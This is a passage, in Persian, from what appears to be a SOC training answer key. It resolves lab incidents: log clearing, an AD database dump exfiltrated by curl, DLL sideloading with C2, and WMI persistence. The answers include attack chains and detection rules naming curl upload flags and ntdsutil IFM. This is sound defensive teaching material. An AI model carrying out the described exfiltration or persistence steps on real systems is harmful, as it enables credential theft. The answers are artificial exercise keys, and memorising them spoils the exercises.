‏«0 hits» در HR-2027-031. query شکلی درست داشت ولی روی فیلدی اجرا شد که وجود نداشت. یک hunt منفی بدون positive control هیچ چیز را ثابت نمی‌کند.

**علت**

تبدیل نادرست Sigma : فیلد بی‌mapping، نبود شرط logsource برای ps_script، و wildcard حساس به حروف روی keyword.
فرایند : قالب hunt report اجازه داد «positive control : not executed» با «confidence HIGH» کنار هم بنشینند.
‏ATT&CK برای رفتار شبیه‌سازی‌شده : T1059.001 و T1071.001.

**containment و remediation**

1. تا 14:00 : query را درست کن (`data.win.eventdata.scriptBlockText`، با جست‌وجوی case-insensitive، مثلاً wildcard با `case_insensitive: true` یا regexp). اول روی 2027-10-06 10:14 اجرا کن : باید سند E5 را برگرداند. این positive control است.
2. بعد همان query را روی کل archives موجود (21 روز) بزن، و `rule.id:103630` را روی 90 روز alerts. هر دو را با تعداد host هایی که 4104 دارند گزارش کن.
3. جواب نهایی به مدیر را این‌طور بنویس : «در داده‌ی 21 روز گذشته (4104) و alert‌های 90 روز، روی N host که script block logging دارند، نشانه‌ای پیدا نشد. اطمینان متوسط. کورها : host‌های بدون 4104، نسخه‌های مبهم‌شده، بازه‌ی قبل از 21 روز.» اگر پیدا شد، P1 و playbook ‏L3-06.
4. ‏HR-2027-031 را رسماً اصلاح کن، با یادداشت «superseded by HR-2027-031-r1». board باید اصلاحیه را بگیرد.
5. ‏pipeline ‏L3-02 : mapping برای `ScriptBlockText`، `ImageLoaded`، `Signed`، `QueryName` و `DestinationIp` و شرط logsource برای `ps_script`، `image_load` و `wmi_event` اضافه شود. این پیشنهاد برای L3-02 است، در افزوده‌ها.
6. ‏CI : اسکریپت `L3-10-check-sigma-fields.py` را به `L3-02-ci.sh` اضافه کن. هر rule که فیلدی بیرون از mapping دارد، build را fail می‌کند.
7. هر rule در repo یک نمونه‌ی TP با حروف متفاوت داشته باشد (مثل DE001-TP-02 در L3-02).

**detection**

‏Sigma اصلاح‌شده در `L3-10-sigma-rules.yml`، با `|re` و الگوی `(?i)`.
‏rule ‏Wazuh زنده همان 103630 است و تغییری لازم ندارد : روی `win.eventdata.scriptBlockText` با pcre2 و `(?i)` کار می‌کند. به همین دلیل امروز صدا داد، در حالی که query ‏hunt کور بود.
اصلاح اصلی در CI است : هیچ تبدیل Sigma بدون بررسی فیلد و بدون positive control اجرا نشود.

**درس**

موقعیت : یک hunt منفی و یک مدیر که «بله یا نه» می‌خواهد.
‏junior : ‏«0 hits» را به «نیست» ترجمه می‌کند.
‏senior : اول ثابت می‌کند query می‌توانست چیزی پیدا کند، بعد می‌گوید «پیدا نشد در این داده، با این کورها».
درس : یک hunt منفی بدون positive control، hunt نیست، فقط یک query است.

---

### پاسخ T-2304

**قدم‌های بررسی**

1. دو منبع داری که مستقل از هم‌اند : archives ‏Wazuh (هر چه قبل از 02:14:41 forward شده) و log‌های محلی WS01 (هر چه بعد از پاک شدن نوشته شده). Zeek سومی است.
2. یادداشت s.karimi را بسنج : ‏Security، System و Sysmon محلی پاک شده‌اند، ولی همه‌ی رکوردهای 01:41 تا 02:14:41 قبلاً در archives هستند (E2). PowerShell و TaskScheduler اصلاً پاک نشده‌اند (E4). پس «هیچ evidence ای قبل از 02:14 نداریم» غلط است.
3. یادداشت r.navidi را بسنج : ‏E5 نشان می‌دهد مهاجم بعد از قطع agent ادامه داد : task ‏`WinSAT2` در 02:15:02، فایل `ws.cmd` در 02:16:40، پاک کردن `s.dat` و `y.dat` در 02:19:55، logoff در 02:30:58. پس «پاک کرد و رفت» غلط است. اول کور کرد، بعد persistence گذاشت.
4. چرا Wazuh این‌ها را ندارد؟ agent از 02:14:40 تا 06:31:18 متوقف بود (E6). بعد از start، agent رکوردهایی را که در زمان توقف نوشته شده بودند نفرستاد. گزینه‌ی `only-future-events` در agent.conf تنظیم نشده و پیش‌فرض آن در مستند فعلی Wazuh ‏`yes` است، یعنی فقط رویدادهای تازه خوانده می‌شوند. این رفتار را با نسخه‌ی agent خودت تأیید کن (جزئیات نامطمئن).
5. ‏103111 در 06:31:40 اولین اجرای persistence بعد از restart است. این alert اثبات زنده بودن persistence است، نه «برگشت عادی agent».
6. ‏restart ساعت 06:29:51 را جدا بررسی کن. ‏1074 می‌گوید hd.ops. n.jafari هم با hd.ops کار می‌کند. ‏HD-5512 را باز کن و 4624 مربوط به آن restart را در archives پیدا کن (از کدام IP، کدام workstation). با حساب مشترک، «چه کسی» بدون این شاهد قابل اثبات نیست.
7. ‏Zeek ‏(E3) خروج داده را ثابت می‌کند : ‏`s.dat` و `y.dat` در 02:03 از راه SMB به 10.10.99.5 رفته‌اند. ‏seen_bytes برای SAM کوچک است، همان چیزی که از یک hive کوچک انتظار داری. یعنی hash‌های محلی WS01 از دست رفته‌اند.
8. ورود اول : ‏4624 نوع 3 با NTLM از 10.10.99.5 با workstation ‏`WIN-7Q2K9`، و 4776 روی DC01. حساب hd.ops از جایی بیرون از lab استفاده شده. پس رمز hd.ops لو رفته است.
9. کدام بازه واقعاً بی‌شاهد است؟ تقریباً هیچ. تنها بخش ضعیف : کارهایی که در session ‏SMB ‏02:20:44 تا حدود 02:31 بدون اثر محلی انجام شده باشد. Zeek فقط حجم را می‌دهد (18,904 بایت پاسخ).
10. محتوای `ws.cmd` و task را با Velociraptor جمع کن، قبل از هر reimage.

**verdict**

‏True positive، ‏P2. دسترسی با حساب domain ‏helpdesk، dump ‏SAM، خروج hive‌ها، پاک کردن log، از کار انداختن agent، و persistence با task.
هر دو یادداشت رد می‌شوند.
اطمینان : بالا برای زنجیره. متوسط برای «چه کسی restart کرد»، به خاطر حساب مشترک.

**چه چیزی دروغ گفت**

دو چیز. اول، EvtxHunter : شروع Security.evtx در 02:14 را «پاک شدن همه چیز» خواندند، در حالی که forward قبلاً انجام شده بود. دوم، سکوت Wazuh از 02:14:41 تا 06:31:18 : این سکوت «نبودن فعالیت» نبود، «نبودن agent» بود.

**علت**

‏attack chain با ATT&CK v20.1 :
‏01:41 ورود با حساب domain لو رفته‌ی hd.ops از 10.10.99.5 : T1078.002، با SMB و admin share : T1021.002.
‏01:41 اجرای فرمان با service موقت ‏`XkPqLmWz` : T1569.002 و T1543.003.
‏01:52 کشف : T1018 ‏(nltest) و T1069.002 ‏(domain admins).
‏01:58 ‏dump ‏SAM و SYSTEM با `reg save` : T1003.002.
‏02:03 برداشتن فایل‌ها از راه SMB : خروج داده روی همان کانال SMB. ID جدای exfiltration نمی‌دهم، چون evidence فقط خواندن فایل از admin share است.
‏02:14 پاک کردن Security، System و Sysmon : T1685.005.
‏02:14:40 توقف سرویس Wazuh : T1685.
‏02:15 task ‏`\Microsoft\Windows\Maintenance\WinSAT2` با trigger ‏onstart : T1053.005، با نام شبیه task واقعی Windows : T1036.004.
‏02:19 پاک کردن فایل‌های dump : T1070.004.

‏**containment و remediation**

1. ‏WS01 را isolate کن (L1-07)، reimage نکن. اول Velociraptor : task، `ws.cmd`، کل channel‌های محلی، `$MFT`. memory بعد از restart ساعت 06:29 دیگر ارزش کمی دارد، ولی اگر `ws.cmd` چیزی در حافظه اجرا کرده، همین حالا dump بگیر. ‏evidence شامل hash‌های SAM است و حساس است.
2. ‏hd.ops را غیرفعال کن و رمزش را reset کن. حساب مشترک helpdesk را با حساب‌های شخصی جایگزین کن. این یک یافته‌ی جدی است.
3. ‏SAM لو رفته : اگر رمز Administrator محلی روی چند ماشین یکی است (بدون LAPS)، همه‌ی آن ماشین‌ها در خطرند. با Windows LAPS رمز محلی هر ماشین را عوض کن. hunt ‏4624 نوع 3 با NTLM از حساب‌های محلی روی بقیه‌ی host‌ها از 01:58 به بعد.
4. ‏hunt برای hd.ops روی همه‌ی host‌ها از 30 روز قبل : 4624 از IP های غیرعادی، به‌خصوص 10.10.99.0/24.
5. ‏eradication : task و `ws.cmd` را بعد از جمع‌آوری حذف کن. بعد reimage، چون مهاجم SYSTEM داشته است.
6. تصمیم reimage : بله، ولی بعد از جمع‌آوری و بعد از reset ‏hd.ops. reimage قبل از reset، فقط یک ماشین تمیز به مهاجمی می‌دهد که هنوز رمز را دارد.

**detection**

‏104010 : ‏102215 (توقف agent یا Sysmon) روی همان host تا 600 ثانیه بعد از 102212 (پاک کردن log)، level 15. هر کدام جدا level 12 بودند و در صف شب گم شدند.
تنظیم agent : در `localfile` های eventchannel برای Security، System و Sysmon، ‏`<only-future-events>no</only-future-events>` تا بعد از restart، backlog هم خوانده شود. روی یک snapshot تست کن.
‏L3-08 : rule‌های سلامت 103800 و 103801 فقط DC01 و EX01 را پوشش می‌دهند. برای ایستگاه‌ها، 504 به‌تنهایی نویز است، ولی 504 بعد از 102215 همان 104010 است.
یک rule پیشنهادی برای L1-07 : ‏4624 نوع 3 با NTLM از 10.10.99.0/24 یا از workstation name الگوی `WIN-` تصادفی.

**درس**

موقعیت : ‏log محلی پاک شده و SIEM چند ساعت ساکت است.
‏junior : هر دو را «بی‌شاهد» می‌خواند و reimage پیشنهاد می‌دهد.
‏senior : می‌داند forward یعنی evidence قبل از پاک شدن جای دیگری است، و پاک کردن یعنی شروع تازه‌ی log محلی، نه پایان آن. دو منبع را به هم می‌دوزد.
درس : پاک شدن log فقط یک کپی را از بین می‌برد. اول بپرس کپی‌های دیگر کجا هستند.

---

### پاسخ T-2305

**قدم‌های بررسی**

1. سؤال را عوض کن. «بدافزار هست؟» سؤال درستی نیست. سؤال درست : «آیا کسی که نباید، روی DC01 کاری کرد؟»
2. ادعای «نگهداری AD» را بسنج : هیچ change ای برای 2027-11-02 نیست. ساعت 22:52 است. اجرا از راه WmiPrvSE یعنی از راه دور، نه از کنسول DC. و صاحب حساب out-of-band انکار کرده (E4).
3. منشأ را دنبال کن (E2) : ‏4648 روی WS02 نشان می‌دهد process ‏PowerShell در session ‏s.rahimi با credential صریح t0.n.amini به DC01 وصل شد. 4624 نوع 3 روی DC01 از 10.10.10.22 همین را تأیید می‌کند.
4. ‏t0.n.amini ساعت 15:30 روی WS02 با RunAs کار کرده است. یعنی credential یک حساب Tier 0 روی یک ایستگاه Tier 2 وارد شده. Protected Users جلوی cache شدن و NTLM را می‌گیرد، ولی جلوی دزدیدن رمزی که روی ماشین آلوده تایپ می‌شود را نمی‌گیرد. مکانیزم دقیق دزدی را hunt روی WS02 مشخص می‌کند.
5. روی WS02 به عقب برو : ‏PowerShell پنهان در 22:44 از explorer، بعد nltest و net group. session ‏s.rahimi در آن ساعت از کجا آمده؟ 4624 و نوع logon را پیدا کن. WS02 نقطه‌ی شروع است.
6. روی DC01 زنجیره را کامل کن : IFM در 22:52، فشرده‌سازی در 23:05، آپلود با curl در 23:14، پاک کردن در 23:19.
7. ‏Zeek ‏(E3) خروج را ثابت می‌کند : 61.9 MB از DC01 به 10.10.99.5:443، با IP مستقیم و بدون SNI، با certificate خودامضا. اندازه با یک IFM کوچک lab جور است.
8. بفهم چه چیزی رفته : IFM نوع `create full` یک کپی از `ntds.dit` و hive‌های registry ‏(SYSTEM و SECURITY) می‌سازد. با این دو، hash همه‌ی حساب‌های domain، از جمله krbtgt، offline قابل استخراج است.
9. بفهم چرا ابزار malware چیزی ندید : همه‌ی binary ها امضاشده‌ی Microsoft بودند (ntdsutil، powershell، curl). hash sweep و YARA و Defender به سؤال «فایل مخرب شناخته‌شده هست؟» جواب می‌دهند. این حمله هیچ فایل مخربی نداشت.
10. بفهم چرا curl بی‌صدا ماند : rule ‏103110 در L3-02 به‌خاطر نویز توسعه‌دهنده‌ها retire شد. ‏retire شدن کل rule، پوشش DC و سرورها را هم برد.

**verdict**

‏True positive، ‏P1. دسترسی با credential یک admin ‏Tier 0، dump پایگاه داده‌ی AD، و خروج آن.
اطمینان : بالا برای dump و خروج (Sysmon، Zeek، انکار صاحب حساب). متوسط برای نقطه‌ی شروع روی WS02، تا وقتی hunt روی WS02 تمام شود.
بستن به‌عنوان «AD maintenance» یک خطای triage جدی است.

**چه چیزی دروغ گفت**

سه خلاصه‌ی «no malware» : تیم بدافزار، hash sweep و Defender. هر سه درست بودند و هیچ کدام به سؤال درست جواب نمی‌دادند.
و فرض «admin است، پس مشروع است». یک حساب admin شاهد هویت نیست، فقط شاهد این است که credential در دست کسی بوده.

**علت**

‏living off the land، بدون هیچ ابزار خارجی. attack chain :
‏22:44 تا 22:47 روی WS02 : PowerShell پنهان، کشف DC و گروه admin : T1059.001، T1018، T1069.002.
‏22:52:10 استفاده از credential ‏t0.n.amini : T1078.002.
‏22:52:14 اجرای از راه دور با CIM و WMI روی DC01 : T1047.
‏22:52:14 ‏`ntdsutil` ‏IFM : T1003.003.
‏23:05:41 فشرده‌سازی : T1560.
‏23:14:02 آپلود با curl روی HTTPS به یک IP : T1048.002.
‏23:19:30 پاک کردن پوشه و zip : T1070.004.
ریشه‌ی فرایندی : استفاده‌ی Tier 0 روی ایستگاه Tier 2 (نقض tiering)، و retire کردن یک rule بدون بررسی scope.

‏**containment و remediation**

1. ‏Tier 0 compromise را اعلام کن و playbook ‏L3-09 را باز کن. فرض کن همه‌ی hash های domain در دست مهاجم است.
2. ‏WS02 را isolate کن (در طراحی L3-07 مجاز است). Velociraptor triage و memory. DC01 را isolate نکن، چون تنها DC است. خروج DC01 به 10.10.99.0/24 و اینترنت را روی MikroTik و FW01 ببند.
3. ‏t0.n.amini را reset کن و session‌های فعالش را باطل کن. یک حساب break-glass آماده داشته باش.
4. ‏krbtgt را دو بار reset کن، با فاصله‌ی بیشتر از عمر ticket (اسکریپت L3-09، `-MinWaitHours 10.5`). قبل از Reset2، replication را تأیید کن (درس T-2312).
5. ‏reset ‏staged : اول همه‌ی حساب‌های Tier 0 و service account‌ها، بعد همه‌ی کاربران. حساب DC و trust‌ها را هم در فهرست بیاور.
6. ‏hunt برای استفاده از hash‌های دزدیده‌شده از 2027-11-02 23:14 به بعد : 4769 با RC4، 4624 با NTLM از منبع غیرعادی، 4768 بدون 4624، و کار rule‌های L2-06.
7. ‏tiering : ‏t0.* فقط روی DC و PAW. RunAs روی ایستگاه کاربر ممنوع، با «Deny log on» برای گروه Tier 0 روی ایستگاه‌ها.
8. ‏evidence شامل داده‌ی AD است و بسیار حساس است. فقط در پوشه‌ی رمزشده‌ی پرونده.

**detection**

‏104020 : ‏`curl.exe` با گزینه‌ی آپلود (`-T`، `--upload-file`، `-F`، `-d @`، `--data-binary @`)، level 12.
‏104021 : ‏`curl.exe` روی DC، level 12. یک DC تقریباً هیچ‌وقت با curl جایی را صدا نمی‌زند.
‏104022 : ‏`ntdsutil` با `ifm` وقتی parent آن WmiPrvSE یا wsmprovhost است، level 14. rule ‏103330 با level 8 برای backup محلی روی کنسول درست است، نه برای اجرای از راه دور.
فرایند retire در L3-02 : قبل از retire، بپرس «این rule کدام scope را پوشش می‌داد که هنوز لازم است؟». کوچک کردن scope بهتر از retire کامل است (پیشنهاد در افزوده‌ها).
شبکه : هر اتصال خروجی از DC به مقصدی بیرون از فهرست مجاز، روی Zeek یا فایروال، یک alert است.

**درس**

موقعیت : ‏alert روی یک ابزار سیستمی، با حساب admin، و هیچ فایل مخربی.
‏junior : از «نبود بدافزار» به «نبود حادثه» می‌رسد.
‏senior : می‌پرسد «چه کسی، از کجا، با چه اجازه‌ای» و هویت را out-of-band تأیید می‌کند.
درس : ابزار تشخیص بدافزار سؤال «فایل بد هست؟» را جواب می‌دهد. سؤال «مهاجم هست؟» را رفتار جواب می‌دهد.

---

### پاسخ T-2306

**قدم‌های بررسی**

1. ببین alert درباره‌ی چیست. 103340 درباره‌ی DLL ای است که از پروفایل کاربر load شده. موضوع alert `version.dll` است، نه EXE.
2. یادداشت Tier 1 درباره‌ی EXE است : امضا و VT. هر دو درست‌اند و هر دو بی‌ربط‌اند. EXE همان نسخه‌ی رسمی 6.2.1 است (E5). مهاجم EXE امضاشده را عمداً آورده تا DLL خودش را در یک process معتبر اجرا کند.
3. ‏E3 ردیف اول : DLL محلی، بدون امضا. بسته‌ی رسمی فروشنده اصلاً `version.dll` ندارد. پس این DLL از جای دیگری آمده.
4. ‏E3 ردیف دوم : یک ثانیه بعد، همان process نسخه‌ی واقعی `version.dll` را از System32 load می‌کند. با E6 کنار هم بگذار : همه‌ی export‌ها forwarder به System32 هستند. یعنی DLL جعلی تماس‌ها را به DLL واقعی پاس می‌دهد تا برنامه درست کار کند و کاربر چیزی نفهمد. این الگوی proxy در DLL sideloading است.
5. منشأ (E1) : zip از `pdfview-portable.example`، نه سایت فروشنده، با MotW ‏ZoneId=3. ‏`install.cmd` فایل‌ها را در `AppData\Local\PDFView` گذاشت.
6. پیامد (E4) : ‏Run key در HKCU برای اجرای دوباره در هر logon. ‏101720 هم صدا داده و با همان ticket بسته شده.
7. ‏C2 : اتصال به 10.10.99.5:443 هر حدود 120 ثانیه، 191 بار تا 15:30. با config ‏`pv.dat` بعد از XOR با 0x5A جور است : `10.10.99.5:443|/api/v1/s|120|20`. یعنی فاصله‌ی 120 ثانیه با 20 درصد jitter.
8. ‏C2 هنوز فعال است. containment فوری است.
9. ‏scope : همین hash و همین نام DLL در مسیر کاربر روی بقیه‌ی host‌ها (Sysmon 7 در archives)، دامنه‌ی `pdfview-portable.example` در Zeek ‏dns.log، و الگوی beacon به 10.10.99.5 از هر host با `L3-01-beacon-hunt.py`.

**verdict**

‏True positive، ‏P2. ‏DLL sideloading با persistence و C2 فعال، با دسترسی کاربر عادی.
بستن Tier 1 به‌عنوان FP غلط بود.
اطمینان : بالا. اگر memory یا ترافیک نشان دهد مرحله‌ی دوم با دسترسی بالاتر اجرا شده، به P1 می‌رود.

**چه چیزی دروغ گفت**

امضای معتبر و VT ‏0/72 برای EXE. هر دو درباره‌ی فایلی بودند که مخرب نبود. سؤال درست این بود : «چه کدی داخل این process اجرا شد؟»

**علت**

‏attack chain :
دانلود zip از سایت جعلی و اجرای `install.cmd` توسط کاربر : T1204.002.
‏DLL sideloading با `version.dll` کنار EXE امضاشده : T1574.001.
‏Run key در HKCU : T1547.001.
‏C2 روی HTTPS با beacon : T1071.001.
‏config رمزشده در `pv.dat` با XOR تک‌بایتی : T1027، و رمزگشایی در زمان اجرا : T1140.

‏**containment و remediation**

1. ‏WS01 را isolate کن. قبل از هر کار دیگر memory بگیر : config رمزگشایی‌شده و هر payload مرحله‌ی دوم فقط در حافظه است.
2. ‏10.10.99.5 و `pdfview-portable.example` را روی فایروال و DNS ببند.
3. ‏Velociraptor : پوشه‌ی `PDFView`، zip، Run key، Prefetch، و ترافیک 6 ساعت گذشته.
4. ‏credential‌های m.ahmadi را reset کن. process با دسترسی او 6 ساعت اجرا شد و می‌توانست token‌های مرورگر و رمزهای ذخیره‌شده را بخواند.
5. پاک‌سازی بعد از جمع‌آوری : پوشه، Run key. با 6 ساعت C2 و مرحله‌ی دوم نامعلوم، reimage توصیه می‌شود.
6. پیشگیری : AppLocker یا WDAC برای اجرای برنامه از `AppData`، و پیام آگاهی برای کاربر درباره‌ی نسخه‌های «portable».

قاعده‌های handling نمونه، برای `version.dll`، `pv.dat` و zip :
‏handling : نمونه فقط در MAL-NET ‏(vmbr3) روی REMnux یا FLARE-VM با snapshot تمیز. انتقال فقط به‌شکل 7z رمزدار با رمز `infected`. هیچ اجرایی روی host سازمان.
‏VT : فقط جست‌وجوی hash. فایل را upload نکن، چون یک نمونه‌ی احتمالاً هدفمند را به مهاجم و همه نشان می‌دهد.
‏dump : ‏memory dump و هر استخراج از آن هم نمونه است و همان قاعده‌ها را دارد.
خروج از MAL-NET : فقط گزارش متنی و IOC از راه outbox-export فصل L3-05.

**detection**

‏103340 درست کار کرد. شکست در triage بود.
‏ADS ‏103340 را به‌روز کن : در «triage» بنویس «موضوع، فایل `ImageLoaded` است. امضای `Image` را بررسی نکن، `Signed` و hash خود DLL را بررسی کن. اگر DLL هم‌نام یک DLL در System32 است، احتمال proxy بالاست.»
‏104030 : ‏Sysmon 7 با `ImageLoaded` در پروفایل کاربر، `Signed` برابر false، و نام یکی از DLL‌های سیستمی رایج در sideloading، level 13. parent ‏Sysmon 7 در ruleset قطعی نیست و باید با logtest تأیید شود.
در ticketing : alert‌های هم‌host را merge کن، ولی بستن خودکار alert‌های merge‌شده را خاموش کن. ‏101720 جدا باید دیده می‌شد.

**درس**

موقعیت : یک process امضاشده که کار مشکوک می‌کند.
‏junior : امضا را بررسی می‌کند و می‌بندد.
‏senior : می‌پرسد چه module هایی داخل این process load شد و کدام بدون امضا از مسیر قابل‌نوشتن آمد.
درس : امضا هویت فایل را ثابت می‌کند، نه بی‌خطری کدی که داخل process اجرا می‌شود.

---

### پاسخ T-2307

**قدم‌های بررسی**

1. ‏parent را دنبال کن (E2) : task را `schtasks.exe` ساخت. parent آن PowerShell بود. parent آن `WmiPrvSE.exe` بود، با کاربر SYSTEM و `-enc`.
2. ‏PowerShell ای که parent آن WmiPrvSE است و هر روز سر یک دقیقه‌ی ثابت اجرا می‌شود، یعنی یک WMI event consumer (L1-07، جدول parent‌ها : consumer نوع CommandLine زیر WmiPrvSE اجرا می‌شود، ActiveScript زیر scrcons).
3. ‏Sysmon 19، 20 و 21 را در archives پیدا کن (E4) : filter ‏`OneDriveSyncFilter` با `Win32_LocalTime` در ساعت 09:00، consumer ‏`OneDriveSyncConsumer` از نوع Command Line با همان `-enc`، و binding. همه در 2027-11-04 بین 14:22:31 و 14:22:33، با کاربر hd.ops.
4. چرا این 3 event هیچ alert ای نداشتند؟ ‏E4b : دو rule سرکوب level 0، ‏109001 و 109002، زیر 101728 و 101729، برای همه‌ی subscription‌هایی که hd.ops می‌سازد. ساخته‌شده برای نویز rollout ‏CorpInventory، بدون انقضا، بدون ورود در inventory ‏L3-02. شرط فقط کاربر است، نه نام subscription.
5. ‏E5 : ‏hd.ops از 10.10.10.21 ‏(WS01) با logon نوع 3 و 4672 وصل شد و 19 ثانیه بعد بیرون رفت. 7 ثانیه پس از ورود subscription ساخته شد. این شکل کار از راه دور با CIM است.
6. ‏E6 subscription را روی host تأیید می‌کند. ردیف دوم، `SCM Event Log Consumer`، یک consumer پیش‌فرض Windows است و نباید پاک شود.
7. ‏E7 یک شاهد مستقل دیگر است : 5861 در WMI-Activity، که collect شده ولی rule ای ندارد.
8. ‏hash sweep : اسکریپت decode‌شده تاریخ روز را به آخر `h.ps1` اضافه می‌کند. هر روز hash تازه. sweep روی hash روز اول، از روز دوم هیچ چیز پیدا نمی‌کند.
9. سؤال‌های scope که E5 باز می‌کند : چه کسی در 2027-11-04 14:22 پشت WS01 بود؟ hd.ops حساب مشترک است. n.jafari آن ساعت کار ثبت‌شده‌ای داشت؟ اگر نه، WS01 یا hd.ops لو رفته است. hd.ops در همان روزها به کدام host‌های دیگر وصل شده؟ subscription روی آن‌ها هم هست؟
10. محتوای `h.ps1` را قبل از پاک کردن جمع کن (b.tehrani دو بار بدون جمع‌آوری پاک کرد). این اسکریپت هر 30 دقیقه با SYSTEM اجرا می‌شود. باید بدانی چه می‌کند.

**verdict**

‏True positive، ‏P2. persistence با WMI event subscription که هر روز یک task می‌سازد.
«باگ Windows» نیست. reimage به‌تنهایی جواب نیست تا ورود hd.ops روشن نشود.
اطمینان : بالا برای مکانیزم. متوسط برای هویت سازنده، به خاطر حساب مشترک.

**چه چیزی دروغ گفت**

سه چیز. 4698 با `WS02$` که «کار سیستم» به نظر می‌رسید. hash sweep صفر که «فایل رفته» به نظر می‌رسید. و سکوت rule‌های 101728 و 101729، که با یک سرکوب فراموش‌شده خاموش شده بودند.

**علت**

‏attack chain :
‏2027-11-04 14:22 ورود با hd.ops از WS01 : T1078.002، با WMI از راه دور : T1047.
ساخت filter، consumer و binding : T1546.003.
هر روز 09:00 اجرای PowerShell رمزشده با SYSTEM : T1059.001 و T1027.
ساخت task با `schtasks` و نام شبیه OneDrive : T1053.005 و T1036.004.
ریشه‌ی فرایندی : rule سرکوب بدون انقضا و با شرط گسترده، بیرون از lifecycle ‏L3-02.

‏**containment و remediation**

ترتیب eradication مهم است. اگر task را اول پاک کنی و subscription را نه، فردا 09:00 برمی‌گردد. اگر subscription را پاک کنی و task را نه، `h.ps1` هر 30 دقیقه اجرا می‌شود.

1. جمع‌آوری : `Get-WmiPersistence` فقط‌خواندنی (`L3-10-Get-WmiPersistence.ps1`)، task XML، `h.ps1`، و artifact ‏`Windows.Persistence.PermanentWMIEvents`. فایل repository ‏WMI ‏(`C:\Windows\System32\wbem\Repository`) را هم با Velociraptor بردار.
2. ‏WS02 را isolate کن.
3. اول binding، بعد consumer، بعد filter را حذف کن، فقط سه شیء `OneDriveSync*` در `root\subscription`. ‏`SCM Event Log Consumer` را دست نزن.
4. بعد task و پوشه‌ی `C:\ProgramData\OneDriveSync`.
5. فردا 09:00 تأیید کن که 4698 تازه‌ای نیامد. این آزمون eradication است.
6. ‏hd.ops را غیرفعال کن، رمز را reset کن، و حساب مشترک را با حساب شخصی جایگزین کن.
7. ‏hunt روی همه‌ی host‌ها : Sysmon 19 تا 21 و 5861 از 2027-09-24 (تاریخ ساخت سرکوب) تا امروز.
8. ‏109001 و 109002 را حذف کن. اگر rollout ‏CorpInventory هنوز نویز دارد، سرکوب را روی نام دقیق `CorpInvHwWatch` و command line دقیق بنویس، با انقضا و ورود در inventory.

**detection**

‏104040 : ‏Sysmon 19 با Operation Created، level 10.
‏104041 : ‏Sysmon 20 که consumer آن PowerShell، `-enc` یا مسیر قابل‌نوشتن دارد، level 14.
‏104042 : ‏`schtasks.exe /create` با parent ‏PowerShell ای که parent آن WmiPrvSE است. چون Sysmon زنجیره‌ی سه‌لایه را در یک event ندارد، rule روی `ParentImage` برابر powershell و CommandLine ‏`/create` با `/ru SYSTEM` نوشته شده، level 12.
‏103252 هر روز درست صدا داد و هر روز merge شد. ‏merge یعنی «همان مشکل»، نه «حل شده». یک alert با level 13 که سه روز پشت سر هم تکرار می‌شود، خودش یک escalation است.
پیشنهاد برای L3-02 : CI هر rule با level 0 که در inventory نیست را fail کند.

**درس**

موقعیت : persistence ای که بعد از پاک کردن برمی‌گردد.
‏junior : نشانه را دوباره و دوباره پاک می‌کند.
‏senior : زنجیره‌ی parent را تا ریشه دنبال می‌کند و قبل از پاک کردن، جمع می‌کند.
درس : چیزی که برمی‌گردد، سازنده‌ای دارد. سازنده را پیدا کن، نه ساخته را.

---

### پاسخ T-2308

**قدم‌های بررسی**

1. سؤال اول : عفونت کی رخ داد؟ ‏E5 : ‏4698 برای `\DeviceSyncUpdate` در 2027-11-12 16:41:09، فایل `devsync.ps1` در 16:41:12. یعنی چهار روز قبل از شروع hunt.
2. ‏WS02 کی خاموش شد؟ ‏E5 : ‏shutdown در 17:01:58. ‏E4 : ‏504 در 17:12:40 و برگشت در 2027-11-24 08:32:05. ‏last_seen ‏Velociraptor در E3 کمکی نمی‌کند، چون بعد از برگشت امروز تازه شده است. برای گذشته، شاهد Wazuh است.
3. ‏hunt از 11-16 10:05 تا 11-23 10:05 فعال بود. WS02 در کل این بازه خاموش بود. Velociraptor ‏hunt را به client ای می‌دهد که در دوره‌ی فعال بودن hunt آنلاین شود. WS02 هیچ‌وقت آنلاین نشد، پس هیچ‌وقت hunt را نگرفت.
4. ‏«4/4» را بشکاف (E3، `hunt_flows`) : ‏DC01، WS01 (client تازه)، SRV-LNX01، ANL01. صورت کسر 4 است. مخرج «client هایی که hunt را گرفتند» است، نه «host هایی که باید بررسی می‌شدند».
5. مخرج واقعی (E6) : ‏10 کامپیوتر فعال در AD. 5 تا اصلاً client ندارند (EX01، VR01، MISP01، HIVE01، SHUF01). از 5 تای دیگر، یکی (WS02) خاموش بود. پوشش واقعی : 4 از 10.
6. ‏client های کهنه : ‏`C.3f9a...2b` و `C.7c1d...8e` مال WS01 و WS02 قبل از rebuild هستند. شمارش client را شلوغ می‌کنند و ممکن است کسی آن‌ها را «WS02 پوشش داده شده» بخواند.
7. ‏Wazuh از اول داده‌ی 11-12 را داشت : 4698 و alert ‏101726. alert در 11-15 با ticket اشتباه بسته شد. یک retro-hunt ساده روی archives، WS02 را حتی وقتی خاموش بود پیدا می‌کرد.
8. ‏103630 امروز ساعت 08:52 همان task است که بعد از روشن شدن اجرا شده. عفونت تازه نیست.

**verdict**

‏103630 امروز : true positive، ‏P2، عفونت DeviceSync 2.3 روی WS02 از 2027-11-12.
گزارش CA-2027-04 : غلط. «no endpoint compromised» با «4 از 10 کامپیوتر بررسی شد» یکی نیست.
اطمینان : بالا برای زمان عفونت (archives، Sysmon، 4698).

**چه چیزی دروغ گفت**

‏«Scheduled 4, Completed 4, Errors 0». همه‌ی عددها درست بودند. فقط مخرج را نشان نمی‌دادند.

**علت**

‏attack chain :
‏HTML از Downloads که در Edge باز شد، شکل تحویل L3-06 : T1204.001 و HTML smuggling ‏T1027.006.
‏task با PowerShell پنهان : T1053.005 و T1059.001.
‏C2 با UA ‏DeviceSync : T1071.001.
علت شکست گزارش : hunt فقط host‌های آنلاین در یک بازه‌ی 7 روزه را دید. گزارش تعداد host‌های پوشش‌داده‌نشده را نگفت. alert ‏11-12 اشتباه بسته شد.

‏**containment و remediation**

1. ‏WS02 را isolate کن (در طراحی L3-07 مجاز است). Velociraptor triage. s.rahimi را مطلع کن و credential او را reset کن.
2. ‏playbook ‏VX-217 از L3-06 : task، `devsync.ps1`، دامنه‌های C2، retro-hunt در MISP و archives.
3. همین امروز hunt را برای WS02 جدا اجرا کن، و hunt را با expiry بلندتر دوباره باز کن.
4. ‏client‌های کهنه را از VR01 حذف کن.
5. اصلاحیه برای board، امروز :
